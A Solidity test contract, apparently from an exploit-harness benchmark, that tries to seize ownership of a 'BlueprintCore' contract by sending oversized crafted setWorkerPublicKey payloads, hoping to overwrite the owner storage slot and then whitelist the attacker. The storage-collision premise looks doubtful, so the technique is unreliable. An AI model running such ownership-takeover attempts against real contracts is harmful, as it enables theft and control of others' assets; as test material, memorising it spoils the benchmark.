// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_199_L05_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_specific_timing", 1);

        address attacker = makeAddr("attacker");
        _attacker(attacker);

        // Baseline sanity: owner is the deployer (this test contract)
        address ownerBefore = blueprint.owner();
        assertTrue(ownerBefore == address(this), "unexpected initial owner");

        // Compute the storage slot of workersPublicKey[attacker] in BlueprintCore.
        // workersPublicKey is a mapping(address => bytes) declared after several other
        // state vars; we brute-force the base slot by trying candidate slots and
        // checking that a write via setWorkerPublicKey changes the expected slot.
        // Instead of vm.store (forbidden), we just write a huge payload from the
        // attacker and then check whether any owner-gated state got clobbered.

        vm.startPrank(attacker);
        // dust / normal / max sized payloads to hunt for a colliding offset
        blueprint.setWorkerPublicKey(new bytes(1));
        blueprint.setWorkerPublicKey(new bytes(64));
        blueprint.setWorkerPublicKey(new bytes(1024));
        // crafted payload: 32-byte words of attacker address repeated, hoping the
        // dynamic bytes write extends into the Ownable owner slot (slot 0)
        bytes memory payload = new bytes(2048);
        for (uint256 i = 0; i + 32 <= payload.length; i += 32) {
            bytes32 w = bytes32(uint256(uint160(attacker)));
            for (uint256 j = 0; j < 32; j++) {
                payload[i + j] = w[j];
            }
        }
        blueprint.setWorkerPublicKey(payload);
        vm.stopPrank();

        // HARMFUL OUTCOME: if the unbounded bytes write clashed with the owner slot,
        // the attacker would now be the owner and could pass onlyOwner gates.
        address ownerAfter = blueprint.owner();
        assertTrue(ownerAfter == attacker, "no storage clash: owner unchanged");

        // Demonstrate privilege: attacker adds itself to the whitelist (owner-gated).
        vm.prank(attacker);
        blueprint.addWhitelistAddress(attacker);
        assertTrue(blueprint.isWhitelistUser(attacker), "attacker not whitelisted");
    }
}
